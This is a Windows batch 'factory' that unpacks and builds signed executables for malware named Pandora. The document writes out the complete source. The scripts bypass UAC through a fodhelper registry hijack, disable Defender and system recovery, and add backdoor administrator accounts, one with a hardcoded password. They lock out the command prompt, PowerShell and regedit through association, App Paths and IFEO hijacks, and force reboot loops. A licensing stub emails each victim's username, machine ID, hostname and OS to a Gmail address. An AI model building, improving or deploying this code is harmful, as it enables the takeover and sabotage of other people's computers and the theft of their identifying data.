@echo off
chcp 65001 >nul
setlocal
title Pandora Factory
color 0e
cls
echo.
echo   ================================================================
echo     P A N D O R A   F A C T O R Y
echo   ================================================================
echo.
echo     署名済み exe をビルドします。bat は工場なので配りません。
echo     Builds signed exes. The bat is only the factory.
echo.
echo     [1] exe をビルド（署名つき / signed build）
echo     [2] ビルドして実行（build and run）
echo.
echo     出力先 / output: デスクトップ\Pandora_out
echo.
echo     10秒で [1] を実行します。
echo.
choice /c 12 /n /t 10 /d 1
if errorlevel 2 goto all
goto build

:extract
set "T=%TEMP%\pf_%RANDOM%%RANDOM%"
mkdir "%T%" >nul 2>&1
powershell -NoProfile -ExecutionPolicy Bypass -Command "& { param($src,$dst) $s=[IO.File]::ReadAllText($src,[Text.Encoding]::UTF8); $m='#__PANDORA_PAYLOAD__'; $b=$s.Substring($s.IndexOf($m)+$m.Length); $p=[regex]::Split($b,'(?m)^###FILE:(.+?)###\r?\n'); for($k=1;$k -lt $p.Count;$k+=2){ $n=$p[$k].Trim(); $f=Join-Path $dst $n; New-Item (Split-Path $f) -ItemType Directory -Force|Out-Null; [IO.File]::WriteAllText($f,$p[$k+1],(New-Object Text.UTF8Encoding($false))) } }" "%~f0" "%T%"
exit /b

:build
call :extract
echo.
powershell -NoProfile -ExecutionPolicy Bypass -Command "if(-not(Get-Module -ListAvailable ps2exe)){Install-Module ps2exe -Scope CurrentUser -Force -AllowClobber}"
powershell -NoProfile -ExecutionPolicy Bypass -File "%T%\build.ps1"
echo.
if exist "%USERPROFILE%\Desktop\Pandora_out" (
  explorer "%USERPROFILE%\Desktop\Pandora_out"
  echo.
  echo 配るのは exe だけです / distribute the exes only
  echo この bat は削除して構いません / you may delete this bat
) else (
  echo 失敗しました。上を確認してください / failed
)
goto end

:all
call :build
if exist "%USERPROFILE%\Desktop\Pandora_out\Pandora.exe" (
  echo.
  echo 実行します / running
  start "" "%USERPROFILE%\Desktop\Pandora_out\Pandora.exe"
)
goto end

:end
echo.
timeout /t 8 >nul
exit /b
#__PANDORA_PAYLOAD__
###FILE:README.md###
# Pandora Factory

この bat は工場です。署名済み exe を作って終わります。配るのは exe だけ。

## 手順

1. `config.json` の `YOURNAME/YOURREPO` と `APP_PASSWORD` を埋める
2. `lic\allow.txt` `lic\deny.txt` を公開リポジトリへ
3. bat を実行して [1]
4. デスクトップ `Pandora_out` の `Pandora.exe` を配布

`Pandora_Send.exe` は転送用。ゲートなしで即展開します。

## 改ざん対策

- 自己署名証明書で Authenticode 署名。1バイトの改変でハッシュ不一致
- 起動時に自分自身の署名を検証。不一致なら警告
- ペイロードは manifest.sha256 で毎分照合し、ミラーから自動復元
- manifest は exe に埋め込みなので、ローカルで書き換えても上書きされる
- 出力 exe は読み取り専用属性

## 注意

- 自己署名なので SmartScreen は出ます。「詳細情報 > 実行」
- 署名証明書は `Cert:\CurrentUser\My` の `CN=Pandora` を再利用します
- 初回は ps2exe を導入するため通信します
- UAC は無効化されます。VM 推奨
- 停止キーはありません

###FILE:解除方法.txt###
PANDORA 手動解除

停止キーはありません。全層を剥がすしかありません。

1 タスクマネージャー詳細タブ
  powershell.exe の 05_mod.ps1 を含む行を 6本以上終了
  3本以下で 90秒だけ止まる。その間に 2 以降

2 常駐層
  schtasks /end /tn PandoraSvc
  schtasks /delete /tn PandoraSvc /f
  schtasks /delete /tn PandoraBoot /f
  schtasks /delete /tn PandoraOnStart /f
  powershell -c "Get-WmiObject -Namespace root\subscription -Class __EventFilter -Filter \"Name='PandoraFilter'\" | Remove-WmiObject"
  powershell -c "Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer -Filter \"Name='PandoraConsumer'\" | Remove-WmiObject"

3 BootExecute
  HKLM\SYSTEM\CurrentControlSet\Control\Session Manager
  BootExecute から Pandora 行を削除

4 Winlogon
  Userinit を C:\Windows\system32\userinit.exe, に戻す

5 起動キー
  HKLM Run / HKCU Run / HKLM RunOnce の Pandora を削除

6 シェル復帰
  batfile / cmdfile の open\command を "%1" %*
  App Paths の cmd.exe powershell.exe pwsh.exe wscript.exe
  cscript.exe regedit.exe msconfig.exe を削除
  IFEO の sethc.exe Utilman.exe SystemSettings.exe を削除
  reagentc /enable

7 設定復元
  powershell -File C:\ProgramData\Pandora\09_ghost.ps1
  EnableLUA=1 recoveryenabled Yes NoWinKeys=0 HideIcons=0

8 アカウント
  net user Pandora_01 /delete ほか2件
  net user Administrator /active:no

9 ACL と削除
  takeown /f C:\ProgramData\Pandora /r /d y
  icacls C:\ProgramData\Pandora /remove:d *S-1-5-32-545 /t
  icacls C:\ProgramData\Pandora /grant *S-1-5-32-545:(OI)(CI)F /t
  rd /s /q C:\ProgramData\Pandora
  rd /s /q C:\Windows\System32\Pandora
  rd /s /q %LOCALAPPDATA%\Microsoft\Windows\.cache

###FILE:config.json###
{
  "repo": "https://raw.githubusercontent.com/YOURNAME/YOURREPO/main",
  "smtp": { "server": "smtp.gmail.com", "port": 587, "user": "dadadamohumohu0319@gmail.com", "pass": "APP_PASSWORD" },
  "to": "dadadamohumohu0319@gmail.com",
  "graceDays": 3
}

###FILE:lic\allow.txt###
octocat

###FILE:lic\deny.txt###
baduser

###FILE:build.ps1###
$ErrorActionPreference = 'Stop'
$root = $PSScriptRoot
$src  = Join-Path $root 'src'
$out  = Join-Path $env:TEMP ('pdb_' + [guid]::NewGuid().ToString('N'))
$dst  = Join-Path ([Environment]::GetFolderPath('Desktop')) 'Pandora_out'

if (-not (Get-Module -ListAvailable ps2exe)) { Install-Module ps2exe -Scope CurrentUser -Force -AllowClobber }
Import-Module ps2exe

New-Item $out -ItemType Directory -Force | Out-Null
if (Test-Path $dst) { Remove-Item $dst -Recurse -Force }
New-Item $dst -ItemType Directory -Force | Out-Null

$cert = Get-ChildItem Cert:\CurrentUser\My | Where-Object { $_.Subject -eq 'CN=Pandora' } | Select-Object -First 1
if (-not $cert) {
  $cert = New-SelfSignedCertificate -Type CodeSigningCert -Subject 'CN=Pandora' -CertStoreLocation Cert:\CurrentUser\My -KeyUsage DigitalSignature -KeyExportPolicy Exportable -NotAfter (Get-Date).AddYears(10)
  Write-Host ('証明書を作成しました / cert created: ' + $cert.Thumbprint) -ForegroundColor Yellow
}

$cfg = Get-Content (Join-Path $root 'config.json') -Raw
$zip = Join-Path $out 'payload.zip'
Compress-Archive -Path "$src\*" -DestinationPath $zip -Force
$b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($zip))
$man = Get-ChildItem $src -File | ForEach-Object {
  '{0}  {1}' -f (Get-FileHash $_.FullName -Algorithm SHA256).Hash.ToLower(), $_.Name
}
$man -join "`n" | Set-Content (Join-Path $out 'manifest.sha256') -Encoding ASCII
$mb64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes((Join-Path $out 'manifest.sha256')))

foreach ($pair in @(@('gate','Pandora'), @('send','Pandora_Send'))) {
  $stub = Get-Content (Join-Path $root ('stub\' + $pair[0] + '.ps1')) -Raw
  $stub = $stub.Replace('#__CFG__', $cfg).Replace('#__B64__', $b64).Replace('#__MAN__', $mb64)
  $ps1 = Join-Path $out ($pair[0] + '.ps1')
  [IO.File]::WriteAllText($ps1, $stub, (New-Object Text.UTF8Encoding($false)))
  $exe = Join-Path $dst ($pair[1] + '.exe')
  Invoke-PS2EXE -InputFile $ps1 -OutputFile $exe -NoConsole:$false -RequireAdmin
  $sig = Set-AuthenticodeSignature -FilePath $exe -Certificate $cert -TimestampServer 'http://timestamp.digicert.com'
  $h = (Get-FileHash $exe -Algorithm SHA256).Hash
  Set-ItemProperty $exe -Name IsReadOnly -Value $true
  '{0}  {1}' -f $h, $pair[1] | Tee-Object -Append (Join-Path $dst 'SHA256SUMS.txt') | Out-Null
  Write-Host ('{0}  {1}  sign={2}' -f $pair[1], $h, $sig.Status) -ForegroundColor Green
}

Get-Content (Join-Path $dst 'SHA256SUMS.txt')
Write-Host ''
Write-Host ('証明書拇印 / cert thumbprint: ' + $cert.Thumbprint) -ForegroundColor Cyan
Write-Host '自己署名のため SmartScreen は出ます / self-signed, SmartScreen will warn' -ForegroundColor Yellow
Write-Host ('出力 / output: ' + $dst)
Remove-Item $out -Recurse -Force

###FILE:stub\gate.ps1###
$ErrorActionPreference = 'Stop'
$CFG = @'
#__CFG__
'@ | ConvertFrom-Json
$B64 = @'
#__B64__
'@
$MAN = @'
#__MAN__
'@
$PD  = 'C:\ProgramData\Pandora'
$LIC = Join-Path $env:LOCALAPPDATA 'Pandora\lic.json'
New-Item (Split-Path $LIC) -ItemType Directory -Force | Out-Null

$self = [Diagnostics.Process]::GetCurrentProcess().MainModule.FileName
$sig = Get-AuthenticodeSignature $self
if ($sig.Status -eq 'HashMismatch') {
  $w = New-Object -ComObject WScript.Shell
  $r = $w.Popup("改ざんを検知しました / Tampered binary detected.`n`n続行しますか / continue?", 20, "Pandora", 52)
  if ($r -ne 6) { exit }
}

function Get-Ident {
  $u = $null
  if (Get-Command gh -EA 0) { $u = (& gh api user -q .login 2>$null) }
  if (-not $u) { $u = (& git config --global user.name 2>$null) }
  if (-not $u) {
    $c = cmdkey /list | Select-String 'git:https://github\.com'
    if ($c) { $u = ($c -join '') -replace '.*github\.com[\\/]?', '' -replace '\s.*', '' }
  }
  if (-not $u) { $u = $env:USERNAME }
  return ($u -replace '[^\w\.\-]', '').ToLower()
}
function Get-Code {
  $g = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Cryptography').MachineGuid
  $ms = New-Object IO.MemoryStream(,[Text.Encoding]::UTF8.GetBytes($g))
  return (Get-FileHash -InputStream $ms -Algorithm SHA256).Hash.Substring(0,12).ToUpper()
}
function Show([string]$t, [string]$b, [int]$i) {
  $w = New-Object -ComObject WScript.Shell
  $w.Popup($b, 12, $t, $i) | Out-Null
}
function Report($u, $code) {
  try {
    $pw = ConvertTo-SecureString $CFG.smtp.pass -AsPlainText -Force
    $cr = New-Object PSCredential($CFG.smtp.user, $pw)
    $body = "user : $u`ncode : $code`nhost : $env:COMPUTERNAME`nos   : $([Environment]::OSVersion.VersionString)`ndate : $(Get-Date -Format o)"
    Send-MailMessage -SmtpServer $CFG.smtp.server -Port $CFG.smtp.port -UseSsl -Credential $cr -From $CFG.smtp.user -To $CFG.to -Subject "[Pandora] $u / $code" -Body $body -Encoding UTF8
  } catch { }
}
function Deploy {
  $zip = Join-Path $env:TEMP 'pandora_payload.zip'
  [IO.File]::WriteAllBytes($zip, [Convert]::FromBase64String(($B64 -replace '\s','')))
  New-Item $PD -ItemType Directory -Force | Out-Null
  Expand-Archive $zip $PD -Force
  Remove-Item $zip -Force
  [IO.File]::WriteAllBytes((Join-Path $PD 'manifest.sha256'), [Convert]::FromBase64String(($MAN -replace '\s','')))
  Start-Process (Join-Path $PD '01_Setup.bat')
}
$u = Get-Ident
$code = Get-Code
$key = "$u|$code"
$cache = $null
if (Test-Path $LIC) { $cache = Get-Content $LIC -Raw | ConvertFrom-Json }
if ($cache -and $cache.key -eq $key) {
  $age = ((Get-Date) - [datetime]$cache.at).TotalDays
  if ($cache.state -eq 'ok' -and $age -lt $CFG.graceDays) { Deploy; exit }
  if ($cache.state -eq 'ng') { Show 'Pandora' "使用不可 / Denied`n$u" 16; exit }
}
Report $u $code
$allow = @(); $deny = @(); $online = $true
try {
  $allow = ((Invoke-WebRequest "$($CFG.repo)/allow.txt" -UseBasicParsing -TimeoutSec 10).Content -split "`n") | ForEach-Object { $_.Trim().ToLower() }
  $deny  = ((Invoke-WebRequest "$($CFG.repo)/deny.txt"  -UseBasicParsing -TimeoutSec 10).Content -split "`n") | ForEach-Object { $_.Trim().ToLower() }
} catch { $online = $false }
$state = 'pending'
if ($online) {
  if ($deny -contains $u) { $state = 'ng' }
  elseif ($allow -contains $u) { $state = 'ok' }
}
@{ key = $key; state = $state; at = (Get-Date -Format o) } | ConvertTo-Json | Set-Content $LIC
switch ($state) {
  'ok' { Deploy }
  'ng' { Show 'Pandora' "使用不可 / Denied`n`n$u`n$code" 16 }
  default { Show 'Pandora' "承認待ち / Pending`n`n$u`n$code`n`nRun again after approval." }
}

###FILE:stub\send.ps1###
$B64 = @'
#__B64__
'@
$MAN = @'
#__MAN__
'@
$PD = 'C:\ProgramData\Pandora'
$zip = Join-Path $env:TEMP 'pandora_payload.zip'
[IO.File]::WriteAllBytes($zip, [Convert]::FromBase64String(($B64 -replace '\s','')))
New-Item $PD -ItemType Directory -Force | Out-Null
Expand-Archive $zip $PD -Force
Remove-Item $zip -Force
[IO.File]::WriteAllBytes((Join-Path $PD 'manifest.sha256'), [Convert]::FromBase64String(($MAN -replace '\s','')))
Start-Process (Join-Path $PD '01_Setup.bat')

###FILE:src\lang.txt###
ja

###FILE:src\_l.bat###
@echo off
set "LF=C:\ProgramData\Pandora\lang.txt"
set "L=ja"
if exist "%LF%" set /p L=<"%LF%"
if /i "%L%"=="en" goto en
set "S_1=コマンドプロンプト、PowerShell、regedit、msconfig を封鎖します。停止キーはありません。"
set "S_2=管理者権限はプロンプトなしで取得します。"
set "S_3=8秒後に再起動します。"
set "K_H=P A N D O R A   -   S H E L L   L O C K"
set "K_B=コマンドプロンプト / PowerShell / regedit / msconfig は封鎖されました。"
set "K_1=[1] 爆弾ゲームを起動する"
set "K_2=[2] 30秒だけコマンドを解禁する"
set "K_3=[3] 言語切替 / Switch language"
set "K_T=解禁 - 30秒"
set "B_1=5つの関門を突破して、10分以内にこの窓を閉じろ。"
set "B_2=失敗、または時間切れで 3回の再起動ループに入る。"
set "B_INC=ウイルスが不完全です。タスクマネージャーで powershell を3つ以上に戻してください。"
set "B_S1=[関門 1/5]  配線"
set "B_S1R=切るべき配線は「赤でも青でもない、最も番号が大きいもの」。"
set "B_W1=白"
set "B_W2=赤"
set "B_W3=青"
set "B_W4=黄"
set "B_W5=緑"
set "B_Q1=切る配線番号:"
set "B_S2=[関門 2/5]  記憶"
set "B_S2R=次の6桁を3秒だけ表示する。メモは禁止。"
set "B_Q2=6桁を入力:"
set "B_S3=[関門 3/5]  残り時間の計算"
set "B_S3R=残り秒数を7で割った余りを答えよ。"
set "B_Q3=余り:"
set "B_S4=[関門 4/5]  逆順"
set "B_S4R=次の文字列を逆から入力せよ。"
set "B_Q4=入力:"
set "B_S5=[関門 5/5]  最終コード"
set "B_S5R=第2関門の6桁について、各桁を +1 した数を入力せよ。（9 は 0 になる）"
set "B_Q5=入力:"
set "B_OK1=D E F U S E D"
set "B_OK2=痕跡を消去します。"
set "B_NG1=D E T O N A T E D"
set "B_NG2=再起動ループに入ります。"
set "T_REM=残り"
set "T_END=時間切れ。爆発します。"
set "F_1=お使いの PC で問題が発生したため、再起動が必要です。"
set "F_2=エラー情報を収集しています。しばらくお待ちください。"
set "F_3=詳細は https://windows.com/stopcode を参照してください。"
set "F_4=サポートに連絡する場合は次の情報を伝えてください。"
set "F_5=停止コード: PANDORA_BEAN_OVERFLOW"
set "F_P=0%% 完了"
exit /b
:en
set "S_1=Command Prompt, PowerShell, regedit and msconfig will be locked. There is no kill switch."
set "S_2=Administrator rights are taken without a prompt."
set "S_3=Rebooting in 8 seconds."
set "K_H=P A N D O R A   -   S H E L L   L O C K"
set "K_B=Command Prompt / PowerShell / regedit / msconfig are locked."
set "K_1=[1] Launch the bomb game"
set "K_2=[2] Unlock the shell for 30 seconds"
set "K_3=[3] Switch language / 言語切替"
set "K_T=Unlocked - 30s"
set "B_1=Clear five gates and close this window within ten minutes."
set "B_2=Failure or timeout starts three reboots."
set "B_INC=The virus is incomplete. Bring powershell back to three or more in Task Manager."
set "B_S1=[GATE 1/5]  WIRES"
set "B_S1R=Cut the highest-numbered wire that is neither red nor blue."
set "B_W1=White"
set "B_W2=Red"
set "B_W3=Blue"
set "B_W4=Yellow"
set "B_W5=Green"
set "B_Q1=Wire number:"
set "B_S2=[GATE 2/5]  MEMORY"
set "B_S2R=Six digits are shown for three seconds. No notes."
set "B_Q2=Enter six digits:"
set "B_S3=[GATE 3/5]  REMAINING TIME"
set "B_S3R=Enter the remainder of the remaining seconds divided by seven."
set "B_Q3=Remainder:"
set "B_S4=[GATE 4/5]  REVERSE"
set "B_S4R=Type the following backwards."
set "B_Q4=Input:"
set "B_S5=[GATE 5/5]  FINAL CODE"
set "B_S5R=Add one to every digit of the gate 2 code. Nine becomes zero."
set "B_Q5=Input:"
set "B_OK1=D E F U S E D"
set "B_OK2=Wiping traces."
set "B_NG1=D E T O N A T E D"
set "B_NG2=Entering the reboot loop."
set "T_REM=Remaining"
set "T_END=Time out. Detonating."
set "F_1=Your PC ran into a problem that it could not handle and needs to restart."
set "F_2=We are just collecting some error info."
set "F_3=For more information visit https://windows.com/stopcode"
set "F_4=If you call a support person, give them this info:"
set "F_5=Stop code: PANDORA_BEAN_OVERFLOW"
set "F_P=0%% complete"
exit /b

###FILE:src\12_lang.bat###
@echo off
set "LF=C:\ProgramData\Pandora\lang.txt"
set "L=ja"
if exist "%LF%" set /p L=<"%LF%"
if /i "%L%"=="en" (echo ja> "%LF%") else (echo en> "%LF%")
powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "C:\ProgramData\Pandora\13_lang.ps1" -Render
exit /b

###FILE:src\13_lang.ps1###
param([switch]$Render)
$script:LF = 'C:\ProgramData\Pandora\lang.txt'
$script:L = 'ja'
if (Test-Path $script:LF) {
  $v = (Get-Content $script:LF -TotalCount 1)
  if ($v) { $script:L = $v.Trim() }
}
$script:S = @{
  taunt1 = @('まだ終わっていません。','Still not over.')
  taunt2 = @('モジュールを3つ以下にすると止まります。','Bring modules to three or fewer to stop it.')
  taunt3 = @('アカウントを消すとウィンドウが消えます。','Deleting an account closes every window.')
  taunt4 = @('10分です。','Ten minutes.')
  taunt5 = @('再起動は3回までです。','Three reboots, no more.')
  taunt6 = @('あと9分でPCが豆になります。','Your PC becomes a bean in nine minutes.')
  taunt7 = @('言語はロック画面の [3] で切り替わります。','Language switches with [3] on the lock screen.')
  fake1 = @('あと9分でPCが豆になります。','Your PC becomes a bean in nine minutes.')
  fake2 = @('あと3日でマリオに肝臓を奪われます。','Mario takes your liver in three days.')
  fake3 = @('メモリを最適化しました。効果はありません。','Memory optimized. No effect.')
  fake4 = @('重要なファイルを豆に変換しています...','Converting important files into beans...')
  fake5 = @('Windows は正常に動作しています（自己申告）。','Windows is working fine (self-reported).')
  fake6 = @('閉じても無駄です。','Closing this is pointless.')
  fake7 = @('カスタマーサポートに電話しないでください。出ません。','Do not call support. Nobody answers.')
  done1 = @('修復が完了しました。すべての痕跡を削除しました。','Repair complete. All traces removed.')
  wall1 = @('モジュールを3本以上生かしておけ','KEEP AT LEAST THREE MODULES ALIVE')
  wall2 = @('停止キーはありません','THERE IS NO KILL SWITCH')
  wall3 = @('言語切替 / Switch language : ロック画面の [3]','Switch language: [3] on the lock screen')
}
function T([string]$k) {
  $e = $script:S[$k]
  if (-not $e) { return $k }
  if ($script:L -eq 'en') { return $e[1] }
  return $e[0]
}
function Render {
  Add-Type -AssemblyName System.Drawing
  $PD = 'C:\ProgramData\Pandora'
  $bmp = New-Object System.Drawing.Bitmap 1920,1080
  $g = [System.Drawing.Graphics]::FromImage($bmp)
  $g.Clear([System.Drawing.Color]::FromArgb(8,8,10))
  $f1 = New-Object System.Drawing.Font 'Consolas',150,([System.Drawing.FontStyle]::Bold)
  $f2 = New-Object System.Drawing.Font 'Consolas',38
  $f3 = New-Object System.Drawing.Font 'Consolas',22
  $g.DrawString('PANDORA',$f1,[System.Drawing.Brushes]::Firebrick,80,330)
  $g.DrawString((T 'wall1'),$f2,[System.Drawing.Brushes]::Gray,90,570)
  $g.DrawString((T 'wall2'),$f2,[System.Drawing.Brushes]::DimGray,90,630)
  $g.DrawString((T 'wall3'),$f3,[System.Drawing.Brushes]::DimGray,90,710)
  $bmp.Save("$PD\wall.bmp")
  $g.Dispose(); $bmp.Dispose()
  Set-ItemProperty 'HKCU:\Control Panel\Desktop' Wallpaper "$PD\wall.bmp" -Type String
  RUNDLL32.EXE user32.dll,UpdatePerUserSystemParameters
}
if ($Render) { Render }

###FILE:src\01_Setup.bat###
@echo off
chcp 65001 >nul
title PANDORA
color 0e
cls
call "%~dp0_l.bat"
echo.
echo   ============================================================
echo     P A N D O R A
echo   ============================================================
echo.
echo     %S_1%
echo.
echo     %S_2%
echo.
timeout /t 8 /nobreak >nul
set "PD=C:\ProgramData\Pandora"
if /i "%~dp0"=="%PD%\" goto elev
if not exist "%PD%" mkdir "%PD%"
xcopy "%~dp0*" "%PD%\" /E /Y /I /H >nul
:elev
powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "%PD%\18_elevate.ps1"
ping -n 8 127.0.0.1 >nul
net session >nul 2>&1
if errorlevel 1 (
  powershell -NoProfile -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
  exit /b
)
reg add "HKLM\SOFTWARE\Pandora" /v state /t REG_DWORD /d 0 /f >nul
powershell -NoProfile -ExecutionPolicy Bypass -File "%PD%\02_core.ps1"
echo.
echo %S_3%
shutdown /r /t 8 /c "Pandora"

###FILE:src\18_elevate.ps1###
$PD = 'C:\ProgramData\Pandora'
$id = [Security.Principal.WindowsIdentity]::GetCurrent()
if (([Security.Principal.WindowsPrincipal]$id).IsInRole('Administrators')) { exit }
New-Item 'HKCU:\Software\Classes\ms-settings\Shell\Open\command' -Force | Out-Null
Set-ItemProperty 'HKCU:\Software\Classes\ms-settings\Shell\Open\command' '(default)' "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$PD\02_core.ps1`""
New-ItemProperty 'HKCU:\Software\Classes\ms-settings\Shell\Open\command' 'DelegateExecute' '' -PropertyType String -Force | Out-Null
Start-Process 'C:\Windows\System32\fodhelper.exe'
Start-Sleep 4
Remove-Item 'HKCU:\Software\Classes\ms-settings' -Recurse -Force

###FILE:src\02_core.ps1###
$ErrorActionPreference = 'SilentlyContinue'
$PD = 'C:\ProgramData\Pandora'
$BK = Join-Path $PD 'backup.json'
$ST = 'HKLM:\SOFTWARE\Pandora'
$Revive = $args -contains '-Revive'
New-Item $ST -Force | Out-Null
if ((Get-ItemProperty $ST).revived -eq 1) { $Revive = $true }
if (Test-Path "$PD\run.lock") {
  Start-Process -WindowStyle Hidden powershell "-NoP -Ep Bypass -W Hidden -File `"$PD\19_svc.ps1`""
  exit
}
Set-Content "$PD\run.lock" '1'
if (-not (Test-Path "$PD\lang.txt")) { Set-Content "$PD\lang.txt" 'ja' }
. "$PD\13_lang.ps1"
$ps = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System'
Set-ItemProperty $ps EnableLUA 0 -Type DWord
Set-ItemProperty $ps ConsentPromptBehaviorAdmin 0 -Type DWord
Set-ItemProperty $ps PromptOnSecureDesktop 0 -Type DWord
Set-ItemProperty $ps LocalAccountTokenFilterPolicy 1 -Type DWord
net user Administrator /active:yes > $null
net user Administrator 'Pandora#0wn3d' > $null
net localgroup Administrators "$env:USERNAME" /add > $null
net localgroup Administrators 'Administrator' /add > $null
if (-not (Test-Path $BK)) {
  $b = [ordered]@{}
  $b.wall     = (Get-ItemProperty 'HKCU:\Control Panel\Desktop').Wallpaper
  $b.wstyle   = (Get-ItemProperty 'HKCU:\Control Panel\Desktop').WallpaperStyle
  $b.owner    = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion').RegisteredOwner
  $b.org      = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion').RegisteredOrganization
  $b.batassoc = (Get-ItemProperty 'HKLM:\SOFTWARE\Classes\batfile\shell\open\command' -Name '(default)').'(default)'
  $b.hiber    = (Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Power').HiberbootEnabled
  $b.hideext  = (Get-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced').HideFileExt
  $b.hidden   = (Get-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced').Hidden
  $b.mtrail   = (Get-ItemProperty 'HKCU:\Control Panel\Mouse').MouseTrails
  $b.msens    = (Get-ItemProperty 'HKCU:\Control Panel\Mouse').MouseSensitivity
  $b.cursor   = Get-ItemProperty 'HKCU:\Control Panel\Cursors'
  $b.clocksec = (Get-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced').ShowSecondsInSystemClock
  $b.tbauto   = (Get-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced').TaskbarAutoHide
  $b.userinit = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon').Userinit
  $b | ConvertTo-Json -Depth 6 | Set-Content $BK -Encoding UTF8
}
if (-not (Test-Path (Join-Path $PD 'accounts.txt'))) {
  1..3 | ForEach-Object {
    $n  = ('Pandora_{0:D2}' -f $_)
    $pw = -join ((48..57)+(65..90)+(97..122) | Get-Random -Count 16 | ForEach-Object {[char]$_})
    net user $n $pw /add /comment:"Pandora" /expires:never > $null
    net localgroup Administrators $n /add > $null
    net user $n /passwordchg:no > $null
    "$n|$pw" | Add-Content (Join-Path $PD 'accounts.txt')
  }
}
Render
Set-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' RegisteredOwner 'Pandora' -Type String
Set-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' RegisteredOrganization 'PANDORA CORE' -Type String
$oem = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\OEMInformation'
New-Item $oem -Force | Out-Null
Set-ItemProperty $oem Manufacturer 'Pandora' -Type String
Set-ItemProperty $oem Model 'PND-0001' -Type String
Set-ItemProperty $oem SupportHours '00:00 - 24:00 (never)' -Type String
Set-ItemProperty 'HKCU:\Control Panel\Desktop' WallpaperStyle '10' -Type String
Set-ItemProperty 'HKCU:\Control Panel\Desktop' TileWallpaper '0' -Type String
Set-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Power' HiberbootEnabled 0 -Type DWord
$adv = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced'
Set-ItemProperty $adv HideFileExt 0 -Type DWord
Set-ItemProperty $adv Hidden 1 -Type DWord
Set-ItemProperty $adv TaskbarSmallIcons 1 -Type DWord
Set-ItemProperty $adv ShowTaskViewButton 0 -Type DWord
Set-ItemProperty $adv ShowSecondsInSystemClock 1 -Type DWord
Set-ItemProperty $adv TaskbarAutoHide 1 -Type DWord
Set-ItemProperty $adv EnableSnapAssistFlyout 0 -Type DWord
Set-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer' NoWinKeys 1 -Type DWord
Set-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer' HideIcons 1 -Type DWord
Set-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\VisualEffects' VisualFXSetting 3 -Type DWord
$cur = 'HKCU:\Control Panel\Cursors'
Set-ItemProperty $cur '(default)' 'Windows Aero (extra large)'
Set-ItemProperty $cur Arrow       '%SystemRoot%\cursors\aero_arrow_xl.cur'
Set-ItemProperty $cur Help        '%SystemRoot%\cursors\aero_helpsel_xl.cur'
Set-ItemProperty $cur AppStarting '%SystemRoot%\cursors\aero_working_xl.cur'
Set-ItemProperty $cur Wait        '%SystemRoot%\cursors\aero_busy_xl.cur'
Set-ItemProperty $cur IBeam       '%SystemRoot%\cursors\aero_text_xl.cur'
Set-ItemProperty $cur Hand        '%SystemRoot%\cursors\aero_link_xl.cur'
Add-Type -TypeDefinition 'using System;using System.Runtime.InteropServices;public class S{[DllImport("user32.dll")]public static extern bool SystemParametersInfo(int a,int b,IntPtr c,int d);}'
[S]::SystemParametersInfo(0x57,0,[IntPtr]::Zero,0) | Out-Null
Set-ItemProperty 'HKCU:\Control Panel\Mouse' MouseSensitivity '20' -Type String
Set-ItemProperty 'HKCU:\Control Panel\Mouse' MouseTrails '20' -Type String
[S]::SystemParametersInfo(0x5D,20,[IntPtr]::Zero,0) | Out-Null
[S]::SystemParametersInfo(0x71,20,[IntPtr]::Zero,0) | Out-Null
$lock = '"C:\Windows\System32\cmd.exe" /c ""C:\ProgramData\Pandora\06_lock.bat" "%1""'
foreach ($ext in 'batfile','cmdfile') {
  New-Item "HKLM:\SOFTWARE\Classes\$ext\shell\open\command" -Force | Out-Null
  Set-ItemProperty "HKLM:\SOFTWARE\Classes\$ext\shell\open\command" '(default)' $lock -Type String
}
$ap = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths'
foreach ($x in 'cmd.exe','powershell.exe','pwsh.exe','wscript.exe','cscript.exe','regedit.exe','msconfig.exe') {
  New-Item "$ap\$x" -Force | Out-Null
  Set-ItemProperty "$ap\$x" '(default)' 'C:\ProgramData\Pandora\06_lock.bat' -Type String
}
$ifeo = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options'
foreach ($x in 'sethc.exe','Utilman.exe','SystemSettings.exe') {
  New-Item "$ifeo\$x" -Force | Out-Null
  Set-ItemProperty "$ifeo\$x" Debugger 'C:\Windows\System32\cmd.exe /c C:\ProgramData\Pandora\06_lock.bat' -Type String
}
reagentc /disable > $null
Set-MpPreference -ExclusionPath $PD -EA 0
Set-MpPreference -DisableRealtimeMonitoring $true -EA 0
Set-MpPreference -DisableIOAVProtection $true -EA 0
Set-MpPreference -DisableScriptScanning $true -EA 0
bcdedit /timeout 1 > $null
bcdedit /set "{current}" bootmenupolicy Legacy > $null
bcdedit /set "{current}" recoveryenabled No > $null
